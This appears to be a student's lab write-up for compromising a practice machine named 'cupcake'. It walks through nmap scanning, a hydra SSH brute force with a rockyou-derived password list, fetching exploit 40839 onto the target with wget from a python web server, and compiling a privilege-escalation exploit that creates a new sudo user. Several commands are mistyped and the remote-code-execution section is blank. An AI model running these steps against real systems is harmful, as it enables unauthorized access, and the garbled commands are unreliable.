## How you determined the versions of the two services exposed by cupcake

 Nmap was used to determine the versions of the services that were running. This was found using the following command.

``` sudo nmap -p 22,80 -A -sV 10.0.5.23 -v ```

This searched the two ports we needed for services and versions.

## How you dealt with parsing nmap result with nmaptocsv

We needed to install the applications to help parse the results this is done with the following commands

``` 
sudo apt install python3-pip
sudo pip install nmaptocsv 

```

Once they are install we used it to pup the content of our scan to a spreadsheet.

```
sudo nmap -=top-ports=100 -Pn 10.0.5.22 -oG 10.0.5.22.top.100.txt
nmaptocsv -i 1-.0.5.22.top100.txt -d ","
```
Now just copy and paste it into excel

## The techniques you used to invoke remote code execution


## The generation of a list of passwords and subsequent ssh bruteforce

we used zcat to search through potential passwords connected to the name samwise. This is the command that was used to do that.

``` zcat /usr/share/worldlists/rockyou.txt.gz | grep "samwise" ```

Then we used hydra to attempt brute force over ssh

```
Hydra -l samwise -P samwise.txt 10.0.5.23 -t 4 ssh
```

## Transfer of files using python and wget

to get the files we need to exploit the machine from our kali box to the target we use the following commands to download and transfer the exploitation. 


on kali
```
searchsploit -m 40839
python3 -m http.server 8086
```
on target as samwise

```
 wget http://10.0.17.76/40839.c
```

This will give us the exploit to run 

## Compiling and running a privilege escalation exploit (It can be different than the demo!)

The exploit we use is the one that we just transferred above. 

```
 gcc 40.839.c -o cow -lpthread -lcrypt
./c
```

These commands will run and then allow you to enter a password for a new sudo user and boom your in. 